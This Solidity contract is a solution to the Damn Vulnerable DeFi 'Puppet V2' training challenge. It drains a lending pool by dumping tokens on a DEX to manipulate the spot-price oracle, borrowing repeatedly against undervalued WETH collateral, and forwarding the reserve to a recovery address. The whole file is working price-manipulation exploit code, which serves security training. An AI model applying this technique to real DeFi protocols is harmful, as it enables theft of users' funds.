// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function deposit() external payable;
}

interface IRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function getAmountsOut(uint256 amountIn, address[] calldata path)
        external
        view
        returns (uint256[] memory amounts);
}

interface IPuppetV2Pool {
    function borrow(uint256 borrowAmount) external;
}

struct Market {
    address token;
    address weth;
    address router;
    address pool;
}

/// Damn Vulnerable DeFi — Puppet V2. The pool prices the token from the
/// pair, and trading with the pair moves that price. Each borrow is sized
/// to what the held WETH covers, and the borrowed tokens are sold again.
contract PuppetV2Exploit {
    /// Sell every token held for WETH.
    function _sellAll(Market memory m) internal {
        address[] memory path = new address[](2);
        path[0] = m.token;
        path[1] = m.weth;
        IRouter(m.router).swapExactTokensForTokens(
            IERC20(m.token).balanceOf(address(this)),
            1,
            path,
            address(this),
            block.timestamp + 1
        );
    }

    /// One borrow sized to the WETH on hand, then another sale.
    function _round(Market memory m) internal {
        address[] memory path = new address[](2);
        path[0] = m.token;
        path[1] = m.weth;
        uint256 wethPerToken = IRouter(m.router).getAmountsOut(1e18, path)[1];

        // The pool wants three times the pair's quote in WETH.
        uint256 affordable =
            IERC20(m.weth).balanceOf(address(this)) * 1e18 / (wethPerToken * 3);
        uint256 left = IERC20(m.token).balanceOf(m.pool);
        IPuppetV2Pool(m.pool).borrow(affordable >= left ? left : affordable * 98 / 100);

        _sellAll(m);
    }

    function attack(
        Market calldata m,
        address recovery,
        uint256 target
    ) external payable {
        IERC20(m.weth).deposit{value: address(this).balance}();
        IERC20(m.token).approve(m.router, type(uint256).max);
        IERC20(m.weth).approve(m.pool, type(uint256).max);
        IERC20(m.weth).approve(m.router, type(uint256).max);

        _sellAll(m);
        while (IERC20(m.token).balanceOf(m.pool) > 0) {
            _round(m);
        }

        // Buy the token back and deliver the pool's reserve to the recovery.
        address[] memory path = new address[](2);
        path[0] = m.weth;
        path[1] = m.token;
        IRouter(m.router).swapExactTokensForTokens(
            IERC20(m.weth).balanceOf(address(this)),
            1,
            path,
            address(this),
            block.timestamp + 1
        );
        IERC20(m.token).transfer(recovery, target);
    }
}
